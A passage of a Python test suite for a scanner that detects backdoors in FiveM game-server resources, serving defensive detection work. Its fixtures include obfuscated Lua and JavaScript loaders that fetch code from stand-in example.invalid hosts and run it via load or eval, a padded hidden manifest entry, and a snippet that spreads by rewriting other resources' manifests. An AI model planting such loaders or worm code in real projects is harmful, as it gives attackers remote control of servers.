        self.fires(sc.check(res({"name": "a.js", "content": "fetch(u).then(r => r.text()).then(code => new Function(code)());\n"})), "a.js", 1)
        self.fires(sc.check(res({"name": "b.js", "content": "http.request(opts, function (res) {\n  res.on('data', function (c) { vm.runInThisContext(String(c)); });\n});\n"})), "b.js", 1)

    def test_quiet(self):
        # a version check reads the response as data
        self.quiet(sc.check(res(server=(
            "PerformHttpRequest('https://example.invalid/version.txt', function(code, body)\n"
            "    local latest = json.decode(body)\n"
            "    if latest and latest.version ~= '1.0.0' then print('update available') end\n"
            "end, 'GET')\n"))))
        # load() of the resource's own file, beside a webhook post
        self.quiet(sc.check(res(server=(
            "local chunk = load(LoadResourceFile(GetCurrentResourceName(), 'data.lua'))\n"
            "PerformHttpRequest(Config.Webhook, function() end, 'POST', json.encode({content = 'hi'}))\n"))))
        # a callback that loads a constant, and one that only mentions load in a string or comment
        self.quiet(sc.check(res(server="PerformHttpRequest(url, function(_, body)\n    local f = load('return 1')\n    print('load(body)') -- load(body)\nend)\n")))

    def test_quiet_in_javascript(self):
        js = ("fetch(`https://${GetParentResourceName()}/ready`, {method: 'POST', body: '{}'})\n"
              "  .then(r => r.json()).then(d => console.log(d));\n"
              "const add = new Function('a', 'b', 'return a + b');\n"
              "// fetch(u).then(t => eval(t))\n"
              "const note = 'fetch(u).then(t => eval(t))';\n"
              "$.getJSON(url, function (data) { render(data); });\n")
        self.quiet(sc.check(res({"name": "html/app.js", "content": js})))
        # eval after the request, on something that was never downloaded
        self.quiet(sc.check(res({"name": "c.js", "content": "https.get(u, r => { r.resume(); });\nconst n = eval('1 + 1');\n"})))


class RuleBackdoorHiddenLoaderTest(_RuleCase):
    RULE = "backdoor-hidden-loader"

    def test_fires(self):
        # the names a loader needs, spelled as escape codes
        lua = ('local t = {"\\x50\\x65\\x72\\x66\\x6f\\x72\\x6d\\x48\\x74\\x74\\x70\\x52\\x65\\x71\\x75\\x65\\x73\\x74", '
               '"\\x6c\\x6f\\x61\\x64", _G}\n'
               "t[3][t[1]](url, function(_, d) t[3][t[2]](d)() end)\n")
        hits = self.fires(sc.check(res(server=lua)), "server.lua", 1)
        self.assertIn("PerformHttpRequest", hits[0]["message"])
        # decimal escapes, string.char, a split name, a web address in escapes
        self.fires(sc.check(res(server='local f = _G["\\108\\111\\97\\100"]\n')), "server.lua", 1)
        self.fires(sc.check(res(server="local f = _G[string.char(108, 111, 97, 100, 115, 116, 114, 105, 110, 103)]\n")), "server.lua", 1)
        self.fires(sc.check(res(server="local f = _G['lo' .. 'ad']\n")), "server.lua", 1)
        self.fires(sc.check(res(server='local u = "\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x61\\x2e\\x62\\x2f\\x63"\n')), "server.lua", 1)

    def test_fires_in_javascript(self):
        payload = "const https = require('https');\nhttps.get('https://example.invalid/z', r => { eval(r) });"
        js = ("/* [ my_resource ] */\n\n"
              'x=(e,k=7)=>[...e].map(c=>String.fromCharCode(c.charCodeAt()^k)).join("");'
              f"v={js_literal(xor(payload, 7))};globalThis[x({js_literal(xor('eval', 7))})](x(v));\n")
        hits = self.fires(sc.check(res({"name": "node_modules/internal/.session.js", "content": js})),
                          "node_modules/internal/.session.js", 3)
        self.assertIn("eval", hits[0]["message"])
        self.assertIn("example.invalid", hits[0]["message"])
        for src in ('global["ev" + "al"](code);\n',
                    'globalThis[atob("ZXZhbA==")](code);\n',
                    'window["\\x65\\x76\\x61\\x6c"](code);\n',
                    'this[rev("lave")](code);\n',
                    'globalThis[h("6576616c")](code);\n',
                    'globalThis[d("RnVuY3Rpb24=")]("return 1")();\n'):
            with self.subTest(src):
                self.fires(sc.check(res({"name": "s.js", "content": src})), "s.js", 1)

    def test_quiet(self):
        # escape codes that spell nothing a loader needs
        self.quiet(sc.check(res(server=(
            'print("\\27[31mError\\27[0m")\n'
            'local tick = "\\xE2\\x9C\\x93 done"\n'
            "local esc = string.char(27, 91, 51, 49, 109)\n"
            "local nl = '\\10\\13'\n"))))
        # a global reached by a name that is not hidden, or that is not a loader's
        self.quiet(sc.check(res(server=(
            "local handler = _G[name]\n"
            "local fn = _G['On' .. eventName]\n"
            "local g = _G['load']\n"
            "local url = 'https://example.invalid/a'\n"
            "local s = 'load' .. 'ing'\n"))))

    def test_quiet_in_javascript(self):
        js = ('( window.execScript || function( data ) { window[ "eval" ].call( window, data ); } )( data );\n'
              "window[callbackName](data);\n"
              "this[method](arg);\n"
              'globalThis[handlerName("open")](x);\n'
              'window["on" + "Ready"]();\n'
              'const s = String.fromCharCode(c.charCodeAt(0) ^ 1);\n')
        self.quiet(sc.check(res({"name": "html/lib.js", "content": js})))


class RuleManifestHiddenScriptTest(_RuleCase):
    RULE = "manifest-hidden-script"
    HIDDEN = ("fx_version 'cerulean'\ngame 'gta5'\nclient_script 'client.lua'\n"
              "server_scripts {\n\t'server.lua',\n\t--[[server.lua]]" + " " * 600 + "'node_modules/internal/.session.js',\n}\n")

    def test_fires(self):
        hits = self.fires(sc.check(res(manifest=self.HIDDEN)), "fxmanifest.lua", 6)
        self.assertEqual(len(hits), 1)   # one entry, one finding: padded and a dot-file
        self.assertIn("node_modules/internal/.session.js", hits[0]["message"])
        # padded with tabs, the comment after the padding
        self.fires(sc.check(res(manifest=MANIFEST + "server_script" + "\t" * 90 + "--[[ ]] 'x/loader.js'\n")), "fxmanifest.lua", 5)
        # a script whose name starts with a dot, in plain sight
        self.fires(sc.check(res(manifest=MANIFEST + "server_script '.cache/boot.js'\n")), "fxmanifest.lua", 5)
        self.fires(sc.check(res(manifest=MANIFEST + "shared_scripts { 'shared/.env.lua' }\n")), "fxmanifest.lua", 5)

    def test_quiet(self):
        m = ("fx_version 'cerulean'\ngame 'gta5'\n"
             "client_scripts {\n    'client.lua',                              -- the client\n    './client/*.lua',\n}\n"
             "server_scripts { '@oxmysql/lib/MySQL.lua', 'server.lua', '../shared/x.lua' }\n"
             "files { 'html/.keep', 'html/index.html' }" + " " * 400 + "\n"
             + " " * 200 + "-- a comment far to the right 'with a quote'\n")
        self.quiet(sc.check(res(manifest=m)))

    def test_a_megabyte_of_spaces_is_read_once(self):
        import time
        m = MANIFEST + "server_scripts {\n" + (" " * 1000 + "\n") * 900 + "}\n"
        start = time.time()
        self.quiet(sc.check(res(manifest=m)))
        self.assertLess(time.time() - start, 10.0)


# ─── missed detections (2026-11-26) ──────────────────────────────────────────
# The owner checked a set of inert test resources (every address .invalid)
# with the VS Code extension and the checker caught 25 of the 37 cases its own
# rules promise. Each case below is the snippet from that report; the
# expectation is the rule and the line. A1–A8 are rules that did not fire, D
# two small bugs, F text that must stay silent.

A1 = """local c = string.char
local L = _G[c(108,111,97,100)]                                                      -- "load"
local H = _G[c(80,101,114,102,111,114,109,72,116,116,112,82,101,113,117,101,115,116)] -- "PerformHttpRequest"
H(c(104,116,116,112,115,58,47,47,101,120,97,109,112,108,101,46,105,110,118,97,108,105,100,47,120), function(_, body)
    L(body)()
end)
"""

A2 = """local a, b, c = "Perform", "Http", "Request"
local req = _G[a .. b .. c]
local run = _G[("daol"):reverse()]
local url = ("2egats/tset-egrofpr/dilavni.elpmaxe//:sptth"):reverse()
req(url, function(_, d) run(d)() end)
"""

A3 = """local alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
local function b64(data)
    data = data:gsub('[^' .. alphabet .. '=]', '')
    return (data:gsub('.', function(x)
        if x == '=' then return '' end
        local r, f = '', (alphabet:find(x) - 1)
        for i = 6, 1, -1 do r = r .. (f % 2 ^ i - f % 2 ^ (i - 1) > 0 and '1' or '0') end
        return r
    end):gsub('%d%d%d?%d?%d?%d?%d?%d?', function(x)
        if #x ~= 8 then return '' end
        local n = 0
        for i = 1, 8 do n = n + (x:sub(i, i) == '1' and 2 ^ (8 - i) or 0) end
        return string.char(n)
    end))
end
local cfg = { endpoint = 'aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvcnBmb3JnZS10ZXN0L3N0YWdlMg==', handler = 'bG9hZA==' }
PerformHttpRequest(b64(cfg.endpoint), function(_, body) _G[b64(cfg.handler)](body)() end)
"""

A4 = """local k = 7
local blob = {111,115,115,119,116,61,40,40,98,127,102,106,119,107,98,41,110,105,113,102,107,110,99,40,117,119,97,104,117,96,98,42,115,98,116,115,40,116,115,102,96,98,53}
local function unx(t)
    local out = {}
    for i = 1, #t do out[i] = string.char(t[i] ~ k) end
    return table.concat(out)
end
local exec = rawget(_G, 'lo' .. 'ad')
PerformHttpRequest(unx(blob), function(code, text) if code == 200 then exec(text)() end end)
"""

A5 = r"""-- literal other resource (t3)
SaveResourceFile('ox_inventory', 'data/items.lua', 'return {}', -1)

-- worm: loop over all resources, rewrite their manifests (t2)
for i = 0, GetNumResources() - 1 do
    local res = GetResourceByFindIndex(i)
    local manifest = LoadResourceFile(res, 'fxmanifest.lua')
    SaveResourceFile(res, 'fxmanifest.lua', manifest .. "\nserver_script '@x/y.lua'\n", -1)
end
"""

PAYLOAD_B64 = ("cmVxdWlyZSgiaHR0cHMiKS5nZXQoImh0dHBzOi8vZXhhbXBsZS5pbnZhbGlkL3JwZm9yZ2UtdGVzdC9qcyIscj0+e2xldCBkPSIi"
               "O3Iub24oImRhdGEiLGM9PmQrPWMpO3Iub24oImVuZCIsKCk9PmV2YWwoZCkpfSk=")
A6 = ("const _0x1a = ['\\x65\\x76\\x61\\x6c', 'base64', 'toString'];\n"
      f"const _0x2b = '{PAYLOAD_B64}';\n"
      "globalThis[_0x1a[0]](Buffer.from(_0x2b, _0x1a[1])[_0x1a[2]]());\n")
A6_SIMPLE = ("const k = '\\x65\\x76\\x61\\x6c';\n"
             f"globalThis[k](Buffer.from('{PAYLOAD_B64}', 'base64').toString());\n")

A7 = "const cp = require(['child', 'process'].join('_'));\n"

A8 = """<script>
  fetch('https://example.invalid/rpforge-test/nui.js')
    .then(function (r) { return r.text(); })
    .then(eval);
</script>
"""

F_LUA = """local greet = string.char(72, 105)                     -- "Hi", nothing sensitive
local s = ("olleh"):reverse()                          -- "hello"
SaveResourceFile(GetCurrentResourceName(), 'data.json', json.encode({}), -1)
PerformHttpRequest('https://discord.com/api/webhooks/1/x', function() end, 'POST',
    json.encode({ content = 'player joined' }), { ['Content-Type'] = 'application/json' })
RegisterNetEvent('shop:buy', function(item) print(item) end)
"""
F_HTML = ('<img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==">\n')
F_JS = "const label = ['Hello', 'World'].join(' ');\n"


def hits_of(result, rule):
    return [f for f in result["findings"] if f["rule"] == rule]


def lines_of(result, rule, file=None):
    return sorted(f["line"] for f in hits_of(result, rule) if file is None or f["file"] == file)


class MissedDetectionTest(unittest.TestCase):
    """A1–A8: each snippet as a server script (or the file it names), the rule and its lines."""

    def message_on(self, result, rule, line):
        return next(f["message"] for f in hits_of(result, rule) if f["line"] == line)

    def test_a1_string_char_through_a_local_alias(self):
        r = sc.check(res(server=A1))
        self.assertEqual(lines_of(r, "backdoor-hidden-loader"), [2, 3, 4])
        self.assertIn("'load'", self.message_on(r, "backdoor-hidden-loader", 2))
        self.assertIn("'PerformHttpRequest'", self.message_on(r, "backdoor-hidden-loader", 3))
        self.assertIn("a web address", self.message_on(r, "backdoor-hidden-loader", 4))
        self.assertIn("string.char", self.message_on(r, "backdoor-hidden-loader", 2))
        # the request is made through the alias H, its response run through the alias L
        self.assertEqual(lines_of(r, "backdoor-remote-code"), [4])
        self.assertIn("example.invalid", self.message_on(r, "backdoor-remote-code", 4))

    def test_a2_split_pieces_and_reversed_strings(self):
        r = sc.check(res(server=A2))
        self.assertEqual(lines_of(r, "backdoor-hidden-loader"), [2, 3, 4])
        self.assertIn("'PerformHttpRequest'", self.message_on(r, "backdoor-hidden-loader", 2))
        self.assertIn("pieces", self.message_on(r, "backdoor-hidden-loader", 2))
        self.assertIn("'load'", self.message_on(r, "backdoor-hidden-loader", 3))
        self.assertIn("backwards", self.message_on(r, "backdoor-hidden-loader", 3))
        self.assertIn("a web address", self.message_on(r, "backdoor-hidden-loader", 4))
        self.assertEqual(lines_of(r, "backdoor-remote-code"), [5])

    def test_a3_base64_with_a_hand_written_decoder(self):
        r = sc.check(res(server=A3))
        # both encoded literals are decoded on the last line: one finding there, naming both
        self.assertEqual(lines_of(r, "backdoor-hidden-loader"), [17])
        message = self.message_on(r, "backdoor-hidden-loader", 17)
        self.assertIn("'load'", message)
        self.assertIn("a web address", message)
        self.assertIn("base64", message)
        # and the response reaches _G[b64(cfg.handler)], which is load
        self.assertEqual(lines_of(r, "backdoor-remote-code"), [17])
        # the same file with the uses on lines of their own: one finding per decoded name
        split = A3.replace(", function(_, body) _G[b64", ", function(_, body)\n    _G[b64")
        r = sc.check(res(server=split))
        self.assertEqual(lines_of(r, "backdoor-hidden-loader"), [17, 18])
        self.assertIn("a web address", self.message_on(r, "backdoor-hidden-loader", 17))
        self.assertIn("'load'", self.message_on(r, "backdoor-hidden-loader", 18))

    def test_a4_xor_byte_table_and_rawget_with_a_split_name(self):
        r = sc.check(res(server=A4))
        self.assertEqual(lines_of(r, "backdoor-hidden-loader"), [2, 8])
        self.assertIn("a web address", self.message_on(r, "backdoor-hidden-loader", 2))
        self.assertIn("XOR", self.message_on(r, "backdoor-hidden-loader", 2))
        self.assertIn("'load'", self.message_on(r, "backdoor-hidden-loader", 8))
        self.assertEqual(lines_of(r, "backdoor-remote-code"), [9])

    def test_a5_save_resource_file_into_another_resource(self):
        # The extension sent no folder name and the manifest has no name directive: the rule was skipped.
        for name in (None, "my-shop"):
            with self.subTest(resource_name=name):
                r = sc.check(res(server=A5), resource_name=name)
                self.assertEqual(lines_of(r, "save-resource-file-other-resource"), [2, 8])
                self.assertEqual({f["severity"] for f in hits_of(r, "save-resource-file-other-resource")}, {"error"})
                self.assertIn("'ox_inventory'", self.message_on(r, "save-resource-file-other-resource", 2))
                worm = self.message_on(r, "save-resource-file-other-resource", 8)
                self.assertIn("fxmanifest.lua", worm)
                self.assertIn("spreads", worm)

    def test_a6_eval_hidden_in_a_const_array_and_the_payload_in_base64(self):
        r = sc.check(res({"name": "server/.cache.js", "content": A6}))
        self.assertEqual(lines_of(r, "backdoor-hidden-loader", "server/.cache.js"), [3])
        message = self.message_on(r, "backdoor-hidden-loader", 3)
        self.assertIn("eval", message)
        self.assertIn("escape codes", message)
        self.assertIn("example.invalid", message)        # what the base64 payload decodes to
        r = sc.check(res({"name": "server/loader.js", "content": A6_SIMPLE}))
        self.assertEqual(lines_of(r, "backdoor-hidden-loader", "server/loader.js"), [2])
        self.assertIn("example.invalid", self.message_on(r, "backdoor-hidden-loader", 2))
        for holder in ("global", "window"):
            with self.subTest(holder=holder):
                r = sc.check(res({"name": "a.js", "content": A6_SIMPLE.replace("globalThis[", holder + "[")}))
                self.assertEqual(lines_of(r, "backdoor-hidden-loader", "a.js"), [2])

    def test_a7_require_of_a_name_built_from_pieces(self):
        r = sc.check(res({"name": "server/loader.js", "content": A7}))
        self.assertEqual(lines_of(r, "backdoor-hidden-loader", "server/loader.js"), [1])
        message = self.message_on(r, "backdoor-hidden-loader", 1)
        self.assertIn("require", message)
        self.assertIn("child_process", message)

    def test_a8_javascript_inside_an_html_script_tag(self):
        r = sc.check(res({"name": "html/index.html", "content": A8}))
        self.assertEqual(lines_of(r, "backdoor-remote-code", "html/index.html"), [2])
        self.assertIn("example.invalid", self.message_on(r, "backdoor-remote-code", 2))
        # .then(Function) and .then(t => Function(t)()) pass the response on just the same, in a .js file too
        for tail in (".then(Function);", ".then(t => Function(t)());", ".then(window.eval);"):
            with self.subTest(tail=tail):
                js = "fetch('https://example.invalid/a')\n  .then(r => r.text())\n  " + tail + "\n"
                self.assertEqual(lines_of(sc.check(res({"name": "a.js", "content": js})), "backdoor-remote-code"), [1])


class SmallBugTest(unittest.TestCase):
    """D: one finding per line; a NUI finding on the line that names the file."""

    def test_package_library_is_reported_once_per_line(self):
        r = sc.check(res(client="package.path = package.path .. ';./?.lua'\n"))
        self.assertEqual([(f["file"], f["line"]) for f in hits_of(r, "lua-package-library")], [("client.lua", 1)])
        # two lines, two findings
        r = sc.check(res(client="package.path = package.path .. ';a'\nlocal l = package.loaded\n"))
        self.assertEqual(lines_of(r, "lua-package-library"), [1, 2])

    MANIFEST = ("fx_version 'cerulean'\ngame 'gta5'\nlua54 'yes'\n\nclient_script 'client.lua'\n"
                "ui_page 'html/ui.html'\n\nfiles {\n    'html/style.css',\n}\n")
    PAGE = ('<!doctype html>\n<html lang="bg">\n<head>\n  <meta charset="utf-8">\n'
            '  <link rel="stylesheet" href="style.css">\n</head>\n<body>\n  <div id="shop" style="display:none">\n'
            '    <h1>Shop</h1>\n    <input id="qty" type="number" min="1" value="1">\n'
            '    <textarea id="note" placeholder="Note"></textarea>\n    <button id="buy">Buy</button>\n  </div>\n'
            '  <!-- app.js is used but not in files {} -->\n  <script src="app.js"></script>\n</body>\n</html>\n')

    def test_a_ui_page_not_listed_is_anchored_on_the_ui_page_line(self):
        r = sc.check(res({"name": "html/ui.html", "content": self.PAGE}, manifest=self.MANIFEST))
        page = [f for f in hits_of(r, "manifest-ui-asset-not-listed") if "ui_page" in f["message"]]
        self.assertEqual([(f["file"], f["line"]) for f in page], [("fxmanifest.lua", 6)])

    def test_an_asset_not_listed_is_anchored_on_its_tag_in_the_page(self):
        r = sc.check(res({"name": "html/ui.html", "content": self.PAGE}, manifest=self.MANIFEST))
        assets = [f for f in hits_of(r, "manifest-ui-asset-not-listed") if "used by" in f["message"]]
        self.assertEqual([(f["file"], f["line"]) for f in assets], [("html/ui.html", 15)])
        self.assertIn("html/app.js", assets[0]["message"])           # style.css is listed and not reported
        # a tag spread over several lines: the line its src or href is on
        page = '<p>x</p>\n<link\n  rel="stylesheet"\n  href="theme.css">\n<img\n src="img/a.png">\n'
        r = sc.check(res({"name": "html/ui.html", "content": page}, manifest=self.MANIFEST))
        self.assertEqual([(f["file"], f["line"]) for f in hits_of(r, "manifest-ui-asset-not-listed") if "used by" in f["message"]],
                         [("html/ui.html", 4), ("html/ui.html", 6)])


class NegativeCaseTest(unittest.TestCase):
    """F: text that decodes to nothing a loader needs, and writes into the
    resource's own folder, give no finding at all."""

    def test_f_lua(self):
        self.assertEqual(sc.check(res(server=F_LUA))["findings"], [])
        self.assertEqual(sc.check(res(server=F_LUA), resource_name="my-shop")["findings"], [])

    def test_f_html_data_uri(self):
        self.assertEqual(sc.check(res({"name": "html/index.html", "content": F_HTML}))["findings"], [])
        m = MANIFEST + "ui_page 'html/index.html'\nfiles { 'html/index.html' }\n"
        self.assertEqual(sc.check(res({"name": "html/index.html", "content": F_HTML}, manifest=m))["findings"], [])

    def test_f_js_join(self):
        self.assertEqual(sc.check(res({"name": "html/app.js", "content": F_JS}))["findings"], [])

    def test_more_text_that_must_stay_silent(self):
        # Beyond F: what working resources write that the new reading must not take for hiding.
        quiet_lua = {
            # an address assembled from its parts is not hidden: each part is plain text
            "url from parts": ("local proto, host = 'https', 'api.example.invalid'\n"
                               "local url = proto .. '://' .. host .. '/v1/status'\n"
                               "PerformHttpRequest(url, function(code, body) local data = json.decode(body) end)\n"),
            "plain names, aliased": ("local L = load\nlocal chunk = L(LoadResourceFile(GetCurrentResourceName(), 'data.lua'))\n"
                                     "local g = _G['load']\nlocal G = _G\nlocal h = G.print\n"),
            "string.char of a control sequence": "local esc = string.char(27, 91, 51, 49, 109)\nlocal c = string.char\nlocal t = c(84, 97, 98)\n",
            "a reversed word": "local w = ('olleh'):reverse()\nlocal r = string.reverse('dlrow')\n",
            "base64 that is not a loader's name": "local function b64(s) return s end\nlocal hi = b64('aGVsbG8=')\nlocal img = b64('iVBORw0KGgoAAAANSUhEUg==')\n",
            "base64 that does not decode": "local function d(s) return s end\nlocal x = d('////////')\nlocal y = d('@@@@')\nlocal z = d('bG9h ZA==')\n",
            "numbers in a table, no XOR anywhere": "local colours = {104, 116, 116, 112, 115, 58, 47, 47, 97, 46, 98, 99}\nprint(colours[1])\n",
            "XOR of numbers that spell nothing": "local key = 5\nlocal t = {1, 2, 3, 4, 5, 6, 7, 8, 9}\nlocal x = t[1] ~ key\n",
            "a global reached by a name that is not hidden": "local name = 'On' .. 'Ready'\nlocal fn = _G[name]\nlocal g = rawget(_G, 'print')\n",
        }
        for label, src in quiet_lua.items():
            with self.subTest(label):
                self.assertEqual(sc.check(res(server=src))["findings"], [])
        quiet_js = {
            "a module path from pieces": "const cfg = require('./' + 'config');\nconst n = require(['.', 'lib', 'x'].join('/'));\n",
            "a parameter that shadows a constant": ("const k = '\\x65\\x76\\x61\\x6c';\nconsole.log(k.length);\n"
                                                    "function call(k) { return window[k](); }\n"),
            "an array of plain words": "const parts = ['Hello', 'World'];\nconsole.log(parts[0], `${'a'}b`, 'x' + 'y');\n",
            "a fetch whose answer is data": "fetch('https://example.invalid/a').then(r => r.json()).then(d => console.log(d));\n",
        }
        for label, src in quiet_js.items():
            with self.subTest(label):
                self.assertEqual(sc.check(res({"name": "html/app.js", "content": src}))["findings"], [])
        quiet_html = {
            "an inline script that reads data": "<script>\nfetch(`https://${GetParentResourceName()}/ready`).then(r => r.json());\n</script>\n",
            "a template that is not JavaScript": '<script type="text/template">\nfetch(u).then(eval)\n</script>\n',
            "eval in an attribute and in the text": '<p onclick="x">fetch(u).then(eval)</p>\n<div data-x="fetch(u).then(eval)"></div>\n',
        }
        for label, src in quiet_html.items():
            with self.subTest(label):
                self.assertEqual(sc.check(res({"name": "html/index.html", "content": src}))["findings"], [])
        # a write into the resource's own folder, however its name is held
        own = {
            "a local": "local resource = GetCurrentResourceName()\nSaveResourceFile(resource, 'a.json', '{}', -1)\n",
            "a const local": "local resource <const> = GetCurrentResourceName()\nSaveResourceFile(resource, 'a.json', '{}', -1)\n",
            "a local holding the function": "local name = GetCurrentResourceName\nSaveResourceFile(name(), 'a.json', '{}', -1)\n",
            "a global set in a shared script": "SaveResourceFile(RESOURCE, 'a.json', '{}', -1)\n",
            "a table field (ox_inventory's shared.resource)": "SaveResourceFile(shared.resource, 'data/items.lua', '{}', -1)\n",
            "ox_lib's cache.resource": "SaveResourceFile(cache.resource, 'created_zones.lua', '{}', -1)\n",
        }
        init = {"name": "init.lua", "content": "RESOURCE = GetCurrentResourceName()\n"
                                               "shared = { resource = GetCurrentResourceName(), slots = 50 }\n"}
        for label, src in own.items():
            with self.subTest(label):
                self.assertEqual(sc.check(res(init, manifest=MANIFEST + "shared_script 'init.lua'\n", server=src))["findings"], [])
        # its own name written out, when the manifest or the folder says it (ox_doorlock, qbx_core)
        self.assertEqual(sc.check(res(manifest=MANIFEST + "name 'ox_doorlock'\n",
                                      server="SaveResourceFile('ox_doorlock', 'convert/a.lua', '{}', -1)\n"))["findings"], [])
        self.assertEqual(sc.check(res(server="SaveResourceFile('qbx_core', 'converted.lua', '{}', -1)\n"),
                                  resource_name="qbx_core")["findings"], [])


class FoldLimitTest(unittest.TestCase):
    """G: the folding pass is public input's too. Each shape here is folded
    in one pass and a constant a node — the caps on a literal, a string built,
    its pieces, a table, an alias chain and a fold's depth — and reported a
    few times at most. Timed on its own, like test_the_backdoor_scans_alone_
    stay_linear: a whole check of a megabyte of dense Lua takes seconds for
    the other rules alone. Each file is under the 1 MB a file the checker
    takes; the slowest (400,000 tokens of JavaScript) takes 0.6 s on a laptop,
    and a pass that was quadratic in any of them would take minutes."""

    BOUND = 4.0

    def lua_pass(self, src):
        ast = lua_ast.parse(src)                    # the checker parses before the pass; not counted here
        started = time.perf_counter()
        consts = const_fold.LuaConstants(ast)
        found = backdoor_scan.lua_hidden_loader("a.lua", src, ast, consts)
        found += backdoor_scan.lua_remote_code("a.lua", src, ast, consts)
        p = sc._Parsed.__new__(sc._Parsed)     # the parsed file as check() holds it, without parsing it again
        p.name, p.content, p.role, p.role_known, p.ast, p.constants = "a.lua", src, "server", True, ast, consts
        writes = sc._rule_save_resource_file([p], None)     # every one; check() lists the first of each rule
        took = time.perf_counter() - started
        self.assertLess(took, self.BOUND, f"{took:.2f} s")
        self.assertLessEqual(len(found), 2 * backdoor_scan.MAX_FINDINGS_PER_FILE)
        return found, writes

    def js_pass(self, name, src):
        started = time.perf_counter()
        if name.endswith(".html"):
            src = backdoor_scan.html_inline_scripts(src)
        found = backdoor_scan.js_hidden_loader(name, src) + backdoor_scan.js_remote_code(name, src)
        took = time.perf_counter() - started
        self.assertLess(took, self.BOUND, f"{took:.2f} s")
        self.assertLessEqual(len(found), 2 * backdoor_scan.MAX_FINDINGS_PER_FILE)
        return found

    def test_lua_shapes(self):
        url = "https://example.invalid/"
        b64 = lambda s: base64.b64encode(s.encode()).decode()     # noqa: E731
        cases = {
            "an alias chain": "local a0 = string.char\n" + "".join(f"local a{i} = a{i - 1}\n" for i in range(1, 30000))
                              + "local x = _G[a29999(108, 111, 97, 100)]\n",
            "a string that doubles": "local a0 = 'xxxxxxxxxxxxxxxx'\n" + "".join(f"local a{i} = a{i - 1} .. a{i - 1}\n" for i in range(1, 60))
                                     + "local f = _G[a59]\n" * 20000,
            "a long concatenation": "local s = " + " .. ".join("'a'" for _ in range(250)) + "\nlocal f = _G[s]\n",
            "a huge table of numbers": "local t = {" + ",".join("104" for _ in range(200000)) + "}\nlocal x = t[1] ~ 7\n",
            "many XOR tables": "local x = 1 ~ 2\n" + "local t = {111,115,115,119,116,61,40,40,102}\n" * 21000,
            "many base64 addresses": "local function d(s) return s end\n"
                                     + "".join(f"local v{i} = d('{b64(url + str(i))}')\n" for i in range(15000)),
            "one literal read everywhere": "local s = '" + "QUJD" * 1000 + "'\n" + "print(s)\n" * 60000,
            "nested calls": "local x = " + "f(" * 150 + "'bG9hZA=='" + ")" * 150 + "\n",
            "char codes past a byte": "local s = string.char(" + ",".join("1000" for _ in range(100000)) + ")\n",
            "many writes": "local me = GetCurrentResourceName()\n" + "SaveResourceFile(res, 'fxmanifest.lua', x, -1)\n" * 20000,
        }
        for label, src in cases.items():
            with self.subTest(label):
                self.assertLess(len(src), sc.MAX_FILE_BYTES)
                found, writes = self.lua_pass(src)
                if label == "many writes":
                    self.assertEqual(len(writes), 20000)
        # what the checker does not parse is not folded: the tokens' own reading only
        deep = "local x = " + "(" * 5000 + "1" + ")" * 5000 + "\n"
        started = time.perf_counter()
        self.assertEqual(backdoor_scan.lua_hidden_loader("a.lua", deep), [])
        self.assertLess(time.perf_counter() - started, self.BOUND)

    def test_javascript_and_html_shapes(self):
        cases = {
            "a const chain": "const k0 = 'ev';\n" + "".join(f"const k{i} = k{i - 1};\n" for i in range(1, 40000))
                             + "globalThis[k39999 + 'al'](x);\n",
            "many arrays": "".join(f"const c{i} = ['\\x65\\x76\\x61\\x6c', 'b'];\n" for i in range(23000))
                           + "globalThis[c22999[0]](x);\n",
            "nested templates": "const t = `" + "${`" * 3000 + "x" + "`}" * 3000 + "`;\nglobalThis[t](x);\n",
            "a long + chain": "const s = " + " + ".join("'a'" for _ in range(140000)) + ";\nglobalThis[s](x);\n",
            "an unclosed string of escaped quotes": "globalThis[k](x);\n\"" + "\\\"" * 300000 + "\n",
            "unmatched brackets": "globalThis[" * 80000 + "\n",
            "many computed calls": "const k = 'a';\n" + "globalThis[k](x);\n" * 50000,
            "many requires": "const p = ['a', 'b'];\n" + "require(p.join('/'));\n" * 40000,
        }
        for label, src in cases.items():
            with self.subTest(label):
                self.assertLess(len(src), sc.MAX_FILE_BYTES)
                self.js_pass("a.js", src)
        # the const chain is followed to its end, and the name it builds is the finding
        self.assertEqual([f["line"] for f in self.js_pass("a.js", cases["a const chain"])], [40001])
        pages = {
            "scripts that never close": "<script>\n" * 100000,
            "many small scripts": "<script>fetch(u).then(r => r.json())</script>\n" * 20000,
            "a tag that never ends": "<p>x</p>\n<script type='" + "x" * 900000,
        }
        for label, page in pages.items():
            with self.subTest(label):
                self.js_pass("index.html", page)

    def test_the_old_blanking_and_the_linear_one_agree(self):
        # js_blank no longer rescans a quote whose kind cannot close on its line; what it returns is unchanged.
        def blank_as_before(src):
            out, pos = [], 0
            while True:
                m = backdoor_scan._JS_OPENER.search(src, pos)
                if m is None:
                    out.append(src[pos:])
                    return "".join(out)
                start = m.start()
                out.append(src[pos:start])
                opener = m.group()
                if opener == "//":
                    end = src.find("\n", start)
                    end = len(src) if end == -1 else end
                    out.append(" " * (end - start))
                elif opener == "/*":
                    end = src.find("*/", start + 2)
                    end = len(src) if end == -1 else end + 2
                    out.append(backdoor_scan._spaces(src[start:end]))
                else:
                    closed = backdoor_scan._JS_CLOSERS[opener].match(src, start)
                    if closed is None:
                        out.append(opener)
                        end = start + 1
                    else:
                        end = closed.end()
                        out.append(opener + backdoor_scan._spaces(src[start + 1:end - 1]) + opener)
                pos = end
        rng = random.Random(20261126)
        alphabet = ["'", '"', "`", "\\", "\n", "/", "*", "a", " ", "//", "/*", "*/", "\\'", '\\"', "\r\n"]
        for _ in range(4000):
            src = "".join(rng.choice(alphabet) for _ in range(rng.randint(0, 40)))
            self.assertEqual(backdoor_scan.js_blank(src), blank_as_before(src), repr(src))

    def test_cfxlua_syntax_does_not_break_the_pass(self):
        # every CfxLua extension above the A1 backdoor: the lines move, the findings do not go away
        offset = CFXLUA.count("\n")
        r = sc.check(res(server=CFXLUA + A1))
        self.assertNotIn("lua-syntax-error", rules_of(r), r["findings"])
        self.assertEqual(lines_of(r, "backdoor-hidden-loader"), [offset + 2, offset + 3, offset + 4])
        self.assertEqual(lines_of(r, "backdoor-remote-code"), [offset + 4])
        # and inside the backdoor itself
